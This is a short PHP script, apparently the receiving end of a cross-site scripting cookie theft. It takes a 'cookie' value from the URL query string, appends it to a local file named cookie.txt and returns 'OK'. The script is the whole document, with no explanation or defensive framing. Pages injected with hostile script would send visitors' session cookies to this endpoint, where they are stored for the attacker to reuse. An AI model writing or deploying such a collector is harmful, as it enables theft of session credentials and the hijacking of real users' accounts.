<?php
file_put_contents("cookie.txt", $_GET['cookie'] . "\n", FILE_APPEND);
echo "OK";
?>